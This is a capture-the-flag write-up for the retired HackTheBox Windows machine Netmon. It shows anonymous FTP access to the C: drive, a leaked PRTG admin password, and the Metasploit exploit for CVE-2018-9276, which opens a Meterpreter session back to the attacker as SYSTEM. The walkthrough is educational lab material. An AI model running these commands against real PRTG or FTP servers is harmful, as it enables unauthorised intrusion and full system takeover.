---
title: Netmon
date: 2026-11-29
description: Anonymous FTP hands over the user flag, and a leaked PRTG password gives authenticated RCE as SYSTEM.
kind: machine
os: windows
difficulty: easy
retired: true
tags: [windows, ftp, prtg, cve-2018-9276, metasploit, default-credentials]
map:
  - { node: "attacker", detail: "10.10.15.124", as: attacker }
  - { node: ":21 · FTP", detail: "anonymous → user.txt", as: foothold, via: "anon login" }
  - { node: ":80 · PRTG 18.1.37", detail: "config backup → PrTg@dmin2019", as: user, via: "leaked creds" }
  - { node: "SYSTEM", detail: "authenticated RCE", as: root, via: "CVE-2018-9276" }
mapcaption: "Two independent wins — anonymous FTP for the user flag, a leaked-then-guessed PRTG password for SYSTEM."
---

Netmon is a Windows box with two separate, easy wins. Anonymous FTP serves the whole C: drive, so the user flag is a plain download. Port 80 runs an old build of PRTG Network Monitor that keeps its admin password in a configuration backup, and that password opens an authenticated remote-code-execution path that returns a shell as SYSTEM.

Flags are redacted. HTB doesn't allow posting them.

## Recon

A full TCP scan finds FTP, HTTP, and the usual Windows RPC and SMB ports:

```
sudo nmap -Pn -sS -p- -oA nmap 10.129.230.176
```

```
PORT      STATE SERVICE
21/tcp    open  ftp
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5985/tcp  open  wsman
47001/tcp open  winrm
```

Two of these carry the box: FTP on 21 and the web server on 80.

## FTP Enumeration

The FTP server allows anonymous login and roots the session at `C:\`, so the whole drive is browsable. The user flag sits on the public desktop:

```
ftp 10.129.230.176
Name (10.129.230.176:kryo): anonymous
230 User logged in.
ftp> cd Users\Public\Desktop
ftp> get user.txt
226 Transfer complete.
```

```
cat user.txt
<redacted>
```

That's the user flag with no exploit, just an open FTP share reading a file off the desktop.

## Port 80 / PRTG Enumeration

Port 80 serves PRTG Network Monitor, freeware edition, version 18.1.37.13946.

![PRTG login page](login.png)

That version has a known weakness: it writes the administrator password in clear text into its configuration file and keeps old copies as backups. FTP already gives read access to the whole disk, so the backup is one more download from the same anonymous session:

```
ftp> cd "C:\ProgramData\Paessler\PRTG Network Monitor"
ftp> get "PRTG Configuration.old.bak"
226 Transfer complete.
```

The password is near a `dbpassword` tag:

```
grep -iA2 dbpassword "PRTG Configuration.old.bak"
```

```
<dbpassword>
  <!-- User: prtgadmin -->
  PrTg@dmin2018
</dbpassword>
```

The backup is dated 2018. The live configuration files sitting next to it are dated 2019, which is the hint. The admin rotated the password by bumping the year, so `PrTg@dmin2019` logs into the web interface.

![PRTG dashboard, logged in as the system administrator](dashboard.png)

## Root

PRTG before 18.2.39 lets an authenticated administrator run operating-system commands through a notification setting (CVE-2018-9276). PRTG runs as SYSTEM, so the commands do too. Metasploit's module logs in with the password and handles the rest:

```
use exploit/windows/http/prtg_authenticated_rce
set RHOSTS 10.129.230.176
set ADMIN_PASSWORD PrTg@dmin2019
set LHOST 10.10.15.124
run
```

```
[*] Meterpreter session 1 opened
meterpreter > shell
C:\Windows\system32>whoami
nt authority\system
```

## Loot

The root flag is on the administrator's desktop, readable by the SYSTEM shell:

```
C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
<redacted>
```

## Notes

- The box is two independent findings. Anonymous FTP gives the user flag, and the leaked-then-guessed PRTG password gives root. Neither step depends on the other.
- The password is the teaching point. The 2018 backup wasn't the live secret, but the admin's habit of appending the year made the live one obvious. Changing one predictable character isn't rotating a password.
- FTP serving `C:\` to anonymous users is the root cause of both halves. Read access to a whole disk leaks far more than one flag, and here it handed over the PRTG backup that led to SYSTEM.
